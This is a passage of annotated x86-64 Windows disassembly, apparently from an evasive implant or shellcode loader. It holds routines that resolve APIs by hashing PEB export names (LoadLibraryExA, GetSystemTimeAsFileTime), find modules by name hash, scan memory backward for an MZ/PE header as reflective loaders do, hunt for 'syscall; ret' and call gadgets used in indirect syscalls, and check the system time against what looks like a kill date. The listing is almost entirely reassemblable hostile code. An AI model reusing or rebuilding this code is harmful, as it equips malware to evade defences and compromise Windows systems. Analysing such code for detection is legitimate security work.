.Lb69:
    push rdi
.Lb6a:
    mov rdi, rdx
.Lb6d:
    push rsi
.Lb6e:
    mov rsi, rcx
.Lb71:
    mov rcx, rdx
.Lb74:
    push rbx
.Lb75:
    sub rsp, 0x28
.Lb79:
    call .L2b90
.Lb7e:
    mov dword ptr [rsi + 0x218], 0
.Lb88:
    test eax, eax
.Lb8a:
    jle .Lc43
.Lb90:
    lea r14d, [rax - 1]
.Lb94:
    xor ebx, ebx
.Lb96:
    xor ebp, ebp
.Lb98:
    jmp short .Lbb0
.Lb9a:
    .byte 0x66,0x0f,0x1f,0x44,0x00,0x00   /* nop word ptr [rax + rax] */
.Lba0:
    lea rax, [rbx + 1]
.Lba4:
    cmp r14, rbx
.Lba7:
    je .Lc43
.Lbad:
    mov rbx, rax
.Lbb0:
    cmp byte ptr [rdi + rbx], 0x2c
.Lbb4:
    lea r13d, [rbx + 1]
.Lbb8:
    jne short .Lba0
.Lbba:
    mov r15d, ebx
.Lbbd:
    xor ecx, ecx
.Lbbf:
    sub r15d, ebp
.Lbc2:
    lea edx, [r15 + 1]
.Lbc6:
    call .L1900
.Lbcb:
    movsxd rdx, ebp
.Lbce:
    movsxd r8, r15d
.Lbd1:
    add rdx, rdi
.Lbd4:
    mov r12, rax
.Lbd7:
    mov rcx, rax
.Lbda:
    call .L2b10
.Lbdf:
    mov rdx, r12
.Lbe2:
    mov rcx, rsi
.Lbe5:
    movsxd rbp, dword ptr [rsi + 0x218]
.Lbec:
    call .L1a00
.Lbf1:
    movsxd rdx, dword ptr [rsi + 0x218]
.Lbf8:
    mov qword ptr [rsi + rbp*8 + 0x220], rax
.Lc00:
    cmp qword ptr [rsi + rdx*8 + 0x220], 0
.Lc09:
    mov rax, rdx
.Lc0c:
    je short .Lc17
.Lc0e:
    add eax, 1
.Lc11:
    mov dword ptr [rsi + 0x218], eax
.Lc17:
    mov rax, qword ptr gs:[0x30]
.Lc20:
    mov rax, qword ptr [rax + 0x60]
.Lc24:
    mov r8, r12
.Lc27:
    xor edx, edx
.Lc29:
    mov ebp, r13d
.Lc2c:
    mov rcx, qword ptr [rax + 0x30]
.Lc30:
    call qword ptr [rsi + 0xc8]
.Lc36:
    lea rax, [rbx + 1]
.Lc3a:
    cmp r14, rbx
.Lc3d:
    jne .Lbad
.Lc43:
    add rsp, 0x28
.Lc47:
    pop rbx
.Lc48:
    pop rsi
.Lc49:
    pop rdi
.Lc4a:
    pop rbp
.Lc4b:
    pop r12
.Lc4d:
    pop r13
.Lc4f:
    pop r14
.Lc51:
    pop r15
.Lc53:
    ret
.Lc54:
    nop
.Lc55:
    nop
.Lc56:
    nop
.Lc57:
    nop
.Lc58:
    nop
.Lc59:
    nop
.Lc5a:
    nop
.Lc5b:
    nop
.Lc5c:
    nop
.Lc5d:
    nop
.Lc5e:
    nop
.Lc5f:
    nop
.Lc60:
    test rdx, rdx
.Lc63:
    je short .Lc70
.Lc65:
    .byte 0xe9,0x16,0x00,0x00,0x00   /* jmp 0xc80 */
.Lc6a:
    .byte 0x66,0x0f,0x1f,0x44,0x00,0x00   /* nop word ptr [rax + rax] */
.Lc70:
    xor eax, eax
.Lc72:
    ret
.Lc73:
    nop
.Lc74:
    nop
.Lc75:
    nop
.Lc76:
    nop
.Lc77:
    nop
.Lc78:
    nop
.Lc79:
    nop
.Lc7a:
    nop
.Lc7b:
    nop
.Lc7c:
    nop
.Lc7d:
    nop
.Lc7e:
    nop
.Lc7f:
    nop
.Lc80:
    push r13
.Lc82:
    mov r13, rdx
.Lc85:
    mov eax, 0x21
.Lc8a:
    push r12
.Lc8c:
    push rdi
.Lc8d:
    push rsi
.Lc8e:
    push rbx
.Lc8f:
    mov rbx, rcx
.Lc92:
    mov rcx, r13
.Lc95:
    sub rsp, 0x30
.Lc99:
    lea rdx, [rsp + 0x2e]
.Lc9e:
    mov word ptr [rsp + 0x2e], ax
.Lca3:
    call .L2bc0
.Lca8:
    mov r12, rax
.Lcab:
    lea rcx, [rax + 1]
.Lcaf:
    call .L18a0
.Lcb4:
    sub r12, r13
.Lcb7:
    xor ecx, ecx
.Lcb9:
    lea edx, [r12 + 1]
.Lcbe:
    mov edi, eax
.Lcc0:
    call .L1900
.Lcc5:
    mov r8d, r12d
.Lcc8:
    mov rdx, r13
.Lccb:
    mov rsi, rax
.Lcce:
    mov rcx, rax
.Lcd1:
    call .L2b10
.Lcd6:
    xor r8d, r8d
.Lcd9:
    xor edx, edx
.Lcdb:
    mov rcx, rsi
.Lcde:
    call .L1110
.Lce3:
    mov r12, rax
.Lce6:
    test rax, rax
.Lce9:
    je short .Ld30
.Lceb:
    mov r8, r12
.Lcee:
    mov edx, edi
.Lcf0:
    mov rcx, rbx
.Lcf3:
    call .Lf50
.Lcf8:
    mov r12, rax
.Lcfb:
    mov rax, qword ptr gs:[0x30]
.Ld04:
    mov rax, qword ptr [rax + 0x60]
.Ld08:
    mov r8, rsi
.Ld0b:
    xor edx, edx
.Ld0d:
    mov rcx, qword ptr [rax + 0x30]
.Ld11:
    call qword ptr [rbx + 0xc8]
.Ld17:
    add rsp, 0x30
.Ld1b:
    mov rax, r12
.Ld1e:
    pop rbx
.Ld1f:
    pop rsi
.Ld20:
    pop rdi
.Ld21:
    pop r12
.Ld23:
    pop r13
.Ld25:
    ret
.Ld26:
    .byte 0x66,0x2e,0x0f,0x1f,0x84,0x00,0x00,0x00,0x00,0x00   /* nop word ptr cs:[rax + rax] */
.Ld30:
    xor r8d, r8d
.Ld33:
    mov rdx, rsi
.Ld36:
    mov rcx, rbx
.Ld39:
    call .Lde0
.Ld3e:
    mov r12, rax
.Ld41:
    test rax, rax
.Ld44:
    je short .Lcfb
.Ld46:
    jmp short .Lceb
.Ld48:
    nop
.Ld49:
    nop
.Ld4a:
    nop
.Ld4b:
    nop
.Ld4c:
    nop
.Ld4d:
    nop
.Ld4e:
    nop
.Ld4f:
    nop
.Ld50:
    push rsi
.Ld51:
    mov rsi, rdx
.Ld54:
    mov edx, 0x26d8a9e4   /* API hash 0x26d8a9e4 -> GetSystemTimeAsFileTime */
.Ld59:
    push rbx
.Ld5a:
    mov rbx, rcx
.Ld5d:
    sub rsp, 0x38
.Ld61:
    mov r8, qword ptr [rcx + 8]
.Ld65:
    call .Lf50
.Ld6a:
    lea rcx, [rsp + 0x28]
.Ld6f:
    mov qword ptr [rbx + 0x98], rax
.Ld76:
    call rax
.Ld78:
    mov ecx, dword ptr [rsp + 0x2c]
.Ld7c:
    mov eax, dword ptr [rsp + 0x28]
.Ld80:
    movabs rdx, 0xd6bf94d5e57a42bd
.Ld8a:
    shl rcx, 0x20
.Ld8e:
    add rcx, rax
.Ld91:
    movabs rax, 0xfe624e212ac18000
.Ld9b:
    add rcx, rax
.Ld9e:
    mov rax, rcx
.Lda1:
    imul rdx
.Lda4:
    mov eax, 0
.Lda9:
    add rdx, rcx
.Ldac:
    sar rcx, 0x3f
.Ldb0:
    sar rdx, 0x17
.Ldb4:
    sub rdx, rcx
.Ldb7:
    cmp rdx, rsi
.Ldba:
    cmovge rsi, rax
.Ldbe:
    mov qword ptr [rbx + 0x2d0], rsi
.Ldc5:
    add rsp, 0x38
.Ldc9:
    pop rbx
.Ldca:
    pop rsi
.Ldcb:
    ret
.Ldcc:
    nop
.Ldcd:
    nop
.Ldce:
    nop
.Ldcf:
    nop
.Ldd0:
    lea eax, [rcx - 0x20]
.Ldd3:
    cmp cl, 0x60
.Ldd6:
    cmovbe eax, ecx
.Ldd9:
    ret
.Ldda:
    nop
.Lddb:
    nop
.Lddc:
    nop
.Lddd:
    nop
.Ldde:
    nop
.Lddf:
    nop
.Lde0:
    push rbp
.Lde1:
    mov rbp, rsp
.Lde4:
    push r12
.Lde6:
    mov r12, rdx
.Lde9:
    mov edx, 0x2be62485   /* API hash 0x2be62485 -> LoadLibraryExA */
.Ldee:
    push rsi
.Ldef:
    mov esi, r8d
.Ldf2:
    push rbx
.Ldf3:
    mov rbx, rcx
.Ldf6:
    and rsp, 0xfffffffffffffff0
.Ldfa:
    sub rsp, 0xa0
.Le01:
    mov r8, qword ptr [rcx + 8]
.Le05:
    call .Lf50
.Le0a:
    lea rdx, [rsp + 0x30]
.Le0f:
    mov rcx, rbx
.Le12:
    lea r8, [rsp + 0x2c]
.Le17:
    mov qword ptr [rbx + 0xb0], rax
.Le1e:
    mov qword ptr [rsp + 0x30], rax
.Le23:
    movsxd rax, esi
.Le26:
    mov dword ptr [rsp + 0x2c], 0
.Le2e:
    mov qword ptr [rsp + 0x38], 3
.Le37:
    mov qword ptr [rsp + 0x40], r12
.Le3c:
    mov qword ptr [rsp + 0x48], 0
.Le45:
    mov qword ptr [rsp + 0x50], rax
.Le4a:
    call .L1a70
.Le4f:
    mov edx, dword ptr [rsp + 0x2c]
.Le53:
    test edx, edx
.Le55:
    jne short .Le65
.Le57:
    mov r8d, esi
.Le5a:
    xor edx, edx
.Le5c:
    mov rcx, r12
.Le5f:
    call qword ptr [rbx + 0xb0]
.Le65:
    lea rsp, [rbp - 0x18]
.Le69:
    pop rbx
.Le6a:
    pop rsi
.Le6b:
    pop r12
.Le6d:
    pop rbp
.Le6e:
    ret
.Le6f:
    nop
.Le70:
    push r12
.Le72:
    xor r9d, r9d
.Le75:
    xor r12d, r12d
.Le78:
    push rdi
.Le79:
    mov rdi, rcx
.Le7c:
    mov rcx, r8
.Le7f:
    mov r8d, 0x148
.Le85:
    push rsi
.Le86:
    mov esi, edx
.Le88:
    push rbx
.Le89:
    mov ebx, edx
.Le8b:
    movzx edx, dx
.Le8e:
    sub rsp, 0x48
.Le92:
    mov qword ptr [rsp + 0x38], 0
.Le9b:
    lea rax, [rsp + 0x38]
.Lea0:
    mov qword ptr [rsp + 0x28], 0
.Lea9:
    mov qword ptr [rsp + 0x20], rax
.Leae:
    call qword ptr [rdi + 0x58]
.Leb1:
    test eax, eax
.Leb3:
    jne short .Lf07
.Leb5:
    mov rcx, qword ptr [rsp + 0x38]
.Leba:
    mov r12, rcx
.Lebd:
    test rcx, rcx
.Lec0:
    jne short .Led1
.Lec2:
    jmp short .Leff
.Lec4:
    .byte 0x0f,0x1f,0x40,0x00   /* nop dword ptr [rax] */
.Lec8:
    mov r12, qword ptr [r12]
.Lecc:
    test r12, r12
.Lecf:
    je short .Leff
.Led1:
    cmp word ptr [r12 + 0x10], bx
.Led7:
    jne short .Lec8
.Led9:
    cmp si, 0x10
.Ledd:
    je short .Lf18
.Ledf:
    mov r12, qword ptr [r12 + 0x20]
.Lee4:
    mov rcx, r12
.Lee7:
    call .L2b90
.Leec:
    mov rcx, r12
.Leef:
    mov rdx, rax
.Lef2:
    call .L1900
.Lef7:
    mov rcx, qword ptr [rsp + 0x38]
.Lefc:
    mov r12, rax
.Leff:
    mov edx, 1
.Lf04:
    call qword ptr [rdi + 0x60]
.Lf07:
    add rsp, 0x48
.Lf0b:
    mov rax, r12
.Lf0e:
    pop rbx
.Lf0f:
    pop rsi
.Lf10:
    pop rdi
.Lf11:
    pop r12
.Lf13:
    ret
.Lf14:
    .byte 0x0f,0x1f,0x40,0x00   /* nop dword ptr [rax] */
.Lf18:
    mov r12, qword ptr [r12 + 0x28]
.Lf1d:
    jmp short .Lee4
.Lf1f:
    nop
.Lf20:
    mov eax, ecx
.Lf22:
    xor eax, 9
.Lf25:
    lea edx, [rax + rcx]
.Lf28:
    mov eax, edx
.Lf2a:
    shl eax, 0xd
.Lf2d:
    xor eax, edx
.Lf2f:
    mov edx, eax
.Lf31:
    shr edx, 0x13
.Lf34:
    add eax, edx
.Lf36:
    ret
.Lf37:
    nop
.Lf38:
    nop
.Lf39:
    nop
.Lf3a:
    nop
.Lf3b:
    nop
.Lf3c:
    nop
.Lf3d:
    nop
.Lf3e:
    nop
.Lf3f:
    nop
.Lf40:
    .byte 0xe9,0xdb,0xff,0xff,0xff   /* jmp 0xf20 */
.Lf45:
    nop
.Lf46:
    nop
.Lf47:
    nop
.Lf48:
    nop
.Lf49:
    nop
.Lf4a:
    nop
.Lf4b:
    nop
.Lf4c:
    nop
.Lf4d:
    nop
.Lf4e:
    nop
.Lf4f:
    nop
/* API export resolver (PEB export directory walk, custom name hash) */
.Lf50:
    push rbp
.Lf51:
    mov rbp, rsp
.Lf54:
    push r15
.Lf56:
    push r14
.Lf58:
    push r13
.Lf5a:
    push r12
.Lf5c:
    mov r12, r8
.Lf5f:
    push rdi
.Lf60:
    push rsi
.Lf61:
    mov esi, edx
.Lf63:
    push rbx
.Lf64:
    and rsp, 0xfffffffffffffff0
.Lf68:
    sub rsp, 0x50
.Lf6c:
    movsxd r13, dword ptr [r8 + 0x3c]
.Lf70:
    mov qword ptr [rbp + 0x10], rcx
.Lf74:
    lea rax, [r13 + r8]
.Lf79:
    xor r13d, r13d
.Lf7c:
    mov ebx, dword ptr [rax + 0x88]
.Lf82:
    mov qword ptr [rsp + 0x20], rax
.Lf87:
    add rbx, r8
.Lf8a:
    mov eax, dword ptr [rbx + 0x24]
.Lf8d:
    mov edi, dword ptr [rbx + 0x20]
.Lf90:
    mov dword ptr [rsp + 0x2c], eax
.Lf94:
    mov eax, dword ptr [rbx + 0x1c]
.Lf97:
    add rdi, r8
.Lf9a:
    mov dword ptr [rsp + 0x28], eax
.Lf9e:
    mov eax, dword ptr [rbx + 0x18]
.Lfa1:
    test eax, eax
.Lfa3:
    jne short .Lfba
.Lfa5:
    jmp short .L1010
.Lfa7:
    .byte 0x66,0x0f,0x1f,0x84,0x00,0x00,0x00,0x00,0x00   /* nop word ptr [rax + rax] */
.Lfb0:
    add r13d, 1
.Lfb4:
    cmp dword ptr [rbx + 0x18], r13d
.Lfb8:
    jbe short .L1010
.Lfba:
    mov r15d, r13d
.Lfbd:
    mov ecx, dword ptr [rdi + r15*4]
.Lfc1:
    lea r14, [rcx + r12]
.Lfc5:
    mov rcx, r14
.Lfc8:
    call .L18a0
.Lfcd:
    cmp eax, esi
.Lfcf:
    jne short .Lfb0
.Lfd1:
    mov ecx, dword ptr [rsp + 0x2c]
.Lfd5:
    lea rax, [r12 + r15*2]
.Lfd9:
    mov edx, dword ptr [rsp + 0x28]
.Lfdd:
    mov rsi, qword ptr [rsp + 0x20]
.Lfe2:
    movzx eax, word ptr [rax + rcx]
.Lfe6:
    lea rax, [r12 + rax*4]
.Lfea:
    mov eax, dword ptr [rax + rdx]
.Lfed:
    mov edx, dword ptr [rsi + 0x88]
.Lff3:
    cmp eax, edx
.Lff5:
    jbe short .L1001
.Lff7:
    add edx, dword ptr [rsi + 0x8c]
.Lffd:
    cmp eax, edx
.Lfff:
    jb short .L1028
.L1001:
    add rax, r12
.L1004:
    jmp short .L1012
.L1006:
    .byte 0x66,0x2e,0x0f,0x1f,0x84,0x00,0x00,0x00,0x00,0x00   /* nop word ptr cs:[rax + rax] */
.L1010:
    xor eax, eax
.L1012:
    lea rsp, [rbp - 0x38]
.L1016:
    pop rbx
.L1017:
    pop rsi
.L1018:
    pop rdi
.L1019:
    pop r12
.L101b:
    pop r13
.L101d:
    pop r14
.L101f:
    pop r15
.L1021:
    pop rbp
.L1022:
    ret
.L1023:
    .byte 0x0f,0x1f,0x44,0x00,0x00   /* nop dword ptr [rax + rax] */
.L1028:
    mov rcx, r14
.L102b:
    mov qword ptr [rsp + 0x48], r14
.L1030:
    mov qword ptr [rsp + 0x38], 0
.L1039:
    mov qword ptr [rsp + 0x40], 0
.L1042:
    call .L2b90
.L1047:
    lea rdx, [rsp + 0x40]
.L104c:
    xor r8d, r8d
.L104f:
    mov rcx, r12
.L1052:
    mov word ptr [rsp + 0x40], ax
.L1057:
    add eax, 1
.L105a:
    lea r9, [rsp + 0x38]
.L105f:
    mov word ptr [rsp + 0x42], ax
.L1064:
    mov rax, qword ptr [rbp + 0x10]
.L1068:
    call qword ptr [rax + 0xd8]
.L106e:
    mov rax, qword ptr [rsp + 0x38]
.L1073:
    jmp short .L1012
.L1075:
    nop
.L1076:
    nop
.L1077:
    nop
.L1078:
    nop
.L1079:
    nop
.L107a:
    nop
.L107b:
    nop
.L107c:
    nop
.L107d:
    nop
.L107e:
    nop
.L107f:
    nop
.L1080:
    test rcx, rcx
.L1083:
    je short .L1102
.L1085:
    push rsi
.L1086:
    mov rsi, rdx
.L1089:
    lea rax, [rcx + 0x1000]
.L1090:
    push rbx
.L1091:
    movsxd rdx, dword ptr [rcx + 0x3c]
.L1095:
    mov r11d, dword ptr [rdx + rcx + 0x1c]
.L109a:
    add r11, rax
.L109d:
    cmp rax, r11
.L10a0:
    jae short .L10fd
.L10a2:
    movzx ecx, byte ptr [rcx + 0x1000]
.L10a9:
    movzx edx, byte ptr [rsi]
.L10ac:
    jmp short .L10ba
.L10ae:
    .byte 0x66,0x90   /* nop */
.L10b0:
    cmp r10b, dl
.L10b3:
    je short .L10e8
.L10b5:
    cmp rax, r11
.L10b8:
    jae short .L10fd
.L10ba:
    mov rbx, rax
.L10bd:
    add rax, 1
.L10c1:
    mov r10d, ecx
.L10c4:
    movzx ecx, byte ptr [rax]
.L10c7:
    cmp r8d, 2
.L10cb:
    jne short .L10b0
.L10cd:
    cmp r10b, dl
.L10d0:
    jne short .L10b5
.L10d2:
    cmp cl, byte ptr [rsi + 1]
.L10d5:
    jne short .L10b5
.L10d7:
    mov qword ptr [r9], rbx
.L10da:
    mov eax, 1
.L10df:
    pop rbx
.L10e0:
    pop rsi
.L10e1:
    ret
.L10e2:
    .byte 0x66,0x0f,0x1f,0x44,0x00,0x00   /* nop word ptr [rax + rax] */
.L10e8:
    cmp cl, byte ptr [rsi + 1]
.L10eb:
    jne short .L10b5
.L10ed:
    movzx r10d, byte ptr [rsi + 2]
.L10f2:
    cmp byte ptr [rax + 1], r10b
.L10f6:
    je short .L10d7
.L10f8:
    cmp rax, r11
.L10fb:
    jb short .L10ba
.L10fd:
    xor eax, eax
.L10ff:
    pop rbx
.L1100:
    pop rsi
.L1101:
    ret
.L1102:
    xor eax, eax
.L1104:
    ret
.L1105:
    nop
.L1106:
    nop
.L1107:
    nop
.L1108:
    nop
.L1109:
    nop
.L110a:
    nop
.L110b:
    nop
.L110c:
    nop
.L110d:
    nop
.L110e:
    nop
.L110f:
    nop
/* PEB module lookup by uppercase UTF-16LE module-name hash */
.L1110:
    push rbp
.L1111:
    mov rbp, rsp
.L1114:
    push r13
.L1116:
    push r12
.L1118:
    push rdi
.L1119:
    push rsi
.L111a:
    push rbx
.L111b:
    and rsp, 0xfffffffffffffff0
.L111f:
    sub rsp, 0x90
.L1126:
    mov rax, qword ptr gs:[0x60]
.L112f:
    mov rax, qword ptr [rax + 0x18]
.L1133:
    mov r13, qword ptr [rax + 0x10]
.L1137:
    test r13, r13
.L113a:
    je .L1250
.L1140:
    mov rsi, rcx
.L1143:
    mov ebx, edx
.L1145:
    lea rdi, [rsp + 0x20]
.L114a:
    mov r12d, r8d
.L114d:
    jmp short .L116d
.L114f:
    nop
.L1150:
    mov rcx, r8
.L1153:
    call .L1980
.L1158:
    cmp eax, ebx
.L115a:
    je .L125f
.L1160:
    mov r13, qword ptr [r13]
.L1164:
    test r13, r13
.L1167:
    je .L1250
.L116d:
    cmp qword ptr [r13 + 0x30], 0
.L1172:
    je .L1250
.L1178:
    mov r8, qword ptr [r13 + 0x60]
.L117c:
    test r8, r8
.L117f:
    je .L1250
.L1185:
    test ebx, ebx
.L1187:
    jne short .L1150
.L1189:
    movzx r9d, word ptr [r13 + 0x58]
.L118e:
    mov qword ptr [rsp + 0x20], 0
.L1197:
    mov qword ptr [rsp + 0x28], 0
.L11a0:
    mov qword ptr [rsp + 0x30], 0
.L11a9:
    mov qword ptr [rsp + 0x38], 0
.L11b2:
    mov qword ptr [rsp + 0x40], 0
.L11bb:
    mov qword ptr [rsp + 0x48], 0
.L11c4:
    mov qword ptr [rsp + 0x50], 0
.L11cd:
    mov qword ptr [rsp + 0x58], 0
.L11d6:
    mov qword ptr [rsp + 0x60], 0
.L11df:
    mov qword ptr [rsp + 0x68], 0
.L11e8:
    mov qword ptr [rsp + 0x70], 0
.L11f1:
    mov qword ptr [rsp + 0x78], 0
.L11fa:
    mov dword ptr [rsp + 0x80], 0
.L1205:
    test r9d, r9d
.L1208:
    je short .L122a
.L120a:
    xor ecx, ecx
.L120c:
    xor edx, edx
.L120e:
    xor eax, eax
.L1210:
    movsxd rdx, edx
.L1213:
    add ecx, 1
.L1216:
    movzx edx, byte ptr [r8 + rdx]
.L121b:
    mov byte ptr [rsp + rax + 0x20], dl
.L121f:
    movzx eax, cx
.L1222:
    lea edx, [rax + rax]
.L1225:
    cmp edx, r9d
.L1228:
    jl short .L1210
.L122a:
    mov rdx, rdi
.L122d:
    mov rcx, rsi
.L1230:
    call .L1520
.L1235:
    test eax, eax
.L1237:
    je .L1160
.L123d:
    mov rax, qword ptr [r13 + 0x30]
.L1241:
    lea rsp, [rbp - 0x28]
.L1245:
    pop rbx
.L1246:
    pop rsi
.L1247:
    pop rdi
.L1248:
    pop r12
.L124a:
    pop r13
.L124c:
    pop rbp
.L124d:
    ret
.L124e:
    .byte 0x66,0x90   /* nop */
.L1250:
    xor eax, eax
.L1252:
    lea rsp, [rbp - 0x28]
.L1256:
    pop rbx
.L1257:
    pop rsi
.L1258:
    pop rdi
.L1259:
    pop r12
.L125b:
    pop r13
.L125d:
    pop rbp
.L125e:
    ret
.L125f:
    test r12d, r12d
.L1262:
    je short .L123d
.L1264:
    mov rax, qword ptr [r13 + 0x50]
.L1268:
    jmp short .L1252
.L126a:
    nop
.L126b:
    nop
.L126c:
    nop
.L126d:
    nop
.L126e:
    nop
.L126f:
    nop
.L1270:
    mov rax, qword ptr gs:[0x60]
.L1279:
    mov rax, qword ptr [rax + 0x18]
.L127d:
    jmp short .L1284
.L127f:
    nop
.L1280:
    sub rax, 1
.L1284:
    cmp word ptr [rax], 0x5a4d   /* literal "MZ" */
.L1289:
    jne short .L1280
.L128b:
    movsxd rdx, dword ptr [rax + 0x3c]
.L128f:
    lea rcx, [rdx - 0x40]
.L1293:
    cmp rcx, 0x3bf
.L129a:
    ja short .L1280
.L129c:
    cmp dword ptr [rax + rdx], 0x4550
.L12a3:
    jne short .L1280
.L12a5:
    ret
.L12a6:
    nop
.L12a7:
    nop
.L12a8:
    nop
.L12a9:
    nop
.L12aa:
    nop
.L12ab:
    nop
.L12ac:
    nop
.L12ad:
    nop
.L12ae:
    nop
.L12af:
    nop
.L12b0:
    push rbp
.L12b1:
    mov r10, rcx
.L12b4:
    push rdi
.L12b5:
    push rsi
.L12b6:
    push rbx
.L12b7:
    mov rbx, rdx
.L12ba:
    .byte 0x66,0x0f,0x1f,0x44,0x00,0x00   /* nop word ptr [rax + rax] */
.L12c0:
    mov r10d, dword ptr [r10 + 8]
.L12c4:
    add r10, rbx
.L12c7:
    movzx edi, byte ptr [r10]
.L12cb:
    movzx edx, byte ptr [r10 + 2]
.L12d0:
    shr dil, 3
.L12d4:
    mov rbp, rdx
.L12d7:
    and edi, 4
.L12da:
    test edx, edx
.L12dc:
    je .L13a0
.L12e2:
    xor r11d, r11d
.L12e5:
    xor ecx, ecx
.L12e7:
    jmp short .L12fb
.L12e9:
    .byte 0x0f,0x1f,0x80,0x00,0x00,0x00,0x00   /* nop dword ptr [rax] */
.L12f0:
    add r11d, 8
.L12f4:
    mov ecx, r9d
.L12f7:
    cmp edx, ecx
.L12f9:
    jbe short .L1323
.L12fb:
    mov eax, ecx
.L12fd:
    lea r9d, [rcx + 1]
.L1301:
    movzx eax, byte ptr [r10 + rax*2 + 5]
.L1307:
    mov r8d, eax
.L130a:
    shr r8b, 4
.L130e:
    movzx r8d, r8b
.L1312:
    and eax, 0xf
.L1315:
    je short .L12f0
.L1317:
    cmp eax, 4
.L131a:
    jne short .L1340
.L131c:
    add ecx, 2
.L131f:
    cmp edx, ecx
.L1321:
    ja short .L12fb
.L1323:
    test dil, dil
.L1326:
    je short .L138e
.L1328:
    lea rcx, [rbp + rbp + 4]
.L132d:
    test bpl, 1
.L1331:
    je short .L133b
.L1333:
    add edx, 1
.L1336:
    lea rcx, [rdx + rdx + 4]
.L133b:
    add r10, rcx
.L133e:
    jmp short .L12c0
.L1340:
    cmp eax, 2
.L1343:
    jne short .L134f
.L1345:
    lea r11d, [r11 + r8*8 + 8]
.L134a:
    mov ecx, r9d
.L134d:
    jmp short .L12f7
.L134f:
    cmp eax, 1
.L1352:
    jne short .L134a
.L1354:
    mov eax, r9d
.L1357:
    movzx esi, word ptr [r10 + rax*2 + 4]
.L135d:
    test r8d, r8d
.L1360:
    jne short .L1378
.L1362:
    lea eax, [rsi*8]
.L1369:
    add r11d, eax
.L136c:
    lea ecx, [r9 + 1]
.L1370:
    jmp short .L12f7
.L1372:
    .byte 0x66,0x0f,0x1f,0x44,0x00,0x00   /* nop word ptr [rax + rax] */
.L1378:
    lea eax, [rcx + 2]
.L137b:
    mov r9, rax
.L137e:
    movzx eax, word ptr [r10 + rax*2 + 4]
.L1384:
    shl eax, 0x10
.L1387:
    add eax, esi
.L1389:
    jmp short .L1369
.L138b:
    xor r11d, r11d
.L138e:
    pop rbx
.L138f:
    mov eax, r11d
.L1392:
    pop rsi
.L1393:
    pop rdi
.L1394:
    pop rbp
.L1395:
    ret
.L1396:
    .byte 0x66,0x2e,0x0f,0x1f,0x84,0x00,0x00,0x00,0x00,0x00   /* nop word ptr cs:[rax + rax] */
.L13a0:
    test dil, dil
.L13a3:
    je short .L138b
.L13a5:
    mov ecx, 4
.L13aa:
    jmp short .L133b
.L13ac:
    nop
.L13ad:
    nop
.L13ae:
    nop
.L13af:
    nop
.L13b0:
    movzx r8d, byte ptr [rcx]
.L13b4:
    cmp r8d, 0xcc
.L13bb:
    je short .L1410
.L13bd:
    cmp r8d, 0xc3
.L13c4:
    jne short .L13e5
.L13c6:
    jmp short .L1410
.L13c8:
    .byte 0x0f,0x1f,0x84,0x00,0x00,0x00,0x00,0x00   /* nop dword ptr [rax + rax] */
.L13d0:
    add rcx, 1
.L13d4:
    cmp eax, 0xc3
.L13d9:
    je short .L1410
.L13db:
    cmp eax, 0xcc
.L13e0:
    je short .L1410
.L13e2:
    mov r8d, eax
.L13e5:
    cmp r8d, 0xe8
.L13ec:
    je short .L1418
.L13ee:
    movzx eax, byte ptr [rcx + 1]
.L13f2:
    mov edx, eax
.L13f4:
    cmp r8d, 0xff
.L13fb:
    jne short .L13d0
.L13fd:
    cmp al, 0x15
.L13ff:
    je short .L141d
.L1401:
    and edx, 0xfffffffd
.L1404:
    cmp dl, 0xd0
.L1407:
    jne short .L13d0
.L1409:
    lea rax, [rcx + 2]
.L140d:
    ret
.L140e:
    .byte 0x66,0x90   /* nop */
.L1410:
    xor eax, eax
.L1412:
    ret
.L1413:
    .byte 0x0f,0x1f,0x44,0x00,0x00   /* nop dword ptr [rax + rax] */
.L1418:
    lea rax, [rcx + 5]
.L141c:
    ret
.L141d:
    lea rax, [rcx + 6]
.L1421:
    ret
.L1422:
    nop
.L1423:
    nop
.L1424:
    nop
.L1425:
    nop
.L1426:
    nop
.L1427:
    nop
.L1428:
    nop
.L1429:
    nop
.L142a:
    nop
.L142b:
    nop
.L142c:
    nop
.L142d:
    nop
.L142e:
    nop
.L142f:
    nop
.L1430:
    lea rax, [rcx + 0x14]
.L1434:
    jmp short .L1449
.L1436:
    .byte 0x66,0x2e,0x0f,0x1f,0x84,0x00,0x00,0x00,0x00,0x00   /* nop word ptr cs:[rax + rax] */
.L1440:
    add rcx, 1
.L1444:
    cmp rax, rcx
.L1447:
    je short .L1460
.L1449:
    cmp byte ptr [rcx], 0xf
.L144c:
    jne short .L1440
.L144e:
    cmp byte ptr [rcx + 1], 5
.L1452:
    jne short .L1440
.L1454:
    cmp byte ptr [rcx + 2], 0xc3
.L1458:
    jne short .L1440
.L145a:
    mov rax, rcx
.L145d:
    ret
.L145e:
    .byte 0x66,0x90   /* nop */
.L1460:
    xor eax, eax
.L1462:
    ret
.L1463:
    nop
.L1464:
    nop
.L1465:
    nop
.L1466:
    nop
.L1467:
    nop
.L1468:
    nop
.L1469:
    nop
.L146a:
    nop
.L146b:
    nop
.L146c:
    nop
.L146d:
    nop
.L146e:
    nop
.L146f:
    nop
.L1470:
    mov rax, qword ptr gs:[0x100]
.L1479:
    test rax, rax
.L147c:
    setne al
.L147f:
    movzx eax, al
.L1482:
    ret
.L1483:
    nop
.L1484:
    nop
.L1485:
    nop
.L1486:
    nop
.L1487:
    nop
.L1488:
    nop
.L1489:
    nop
.L148a:
    nop
.L148b:
    nop
.L148c:
    nop
.L148d:
    nop
.L148e:
    nop
.L148f:
    nop
.L1490:
    test rdx, rdx
.L1493:
    je short .L14a0
.L1495:
    .byte 0xe9,0x16,0x00,0x00,0x00   /* jmp 0x14b0 */
.L149a:
    .byte 0x66,0x0f,0x1f,0x44,0x00,0x00   /* nop word ptr [rax + rax] */
.L14a0:
    xor eax, eax
.L14a2:
    ret
.L14a3:
    nop
.L14a4:
    nop
.L14a5:
    nop
.L14a6:
    nop
.L14a7:
    nop
.L14a8:
    nop
.L14a9:
    nop
.L14aa:
    nop
.L14ab:
    nop
.L14ac:
    nop
.L14ad:
    nop
.L14ae:
    nop
.L14af:
    nop
.L14b0:
    push r12
.L14b2:
    mov r12, rdx
.L14b5:
    push rbx
.L14b6:
    sub rsp, 0x38
.L14ba:
    mov rax, qword ptr [rcx + 0xe8]
.L14c1:
    test rax, rax
.L14c4:
    je short .L1500
.L14c6:
    mov rcx, r12
.L14c9:
    lea rdx, [rsp + 0x28]
.L14ce:
    xor r8d, r8d
.L14d1:
    mov qword ptr [rsp + 0x28], 0
.L14da:
    call rax
.L14dc:
    mov rcx, rax
.L14df:
    xor eax, eax
.L14e1:
    test rcx, rcx
.L14e4:
    je short .L14f0
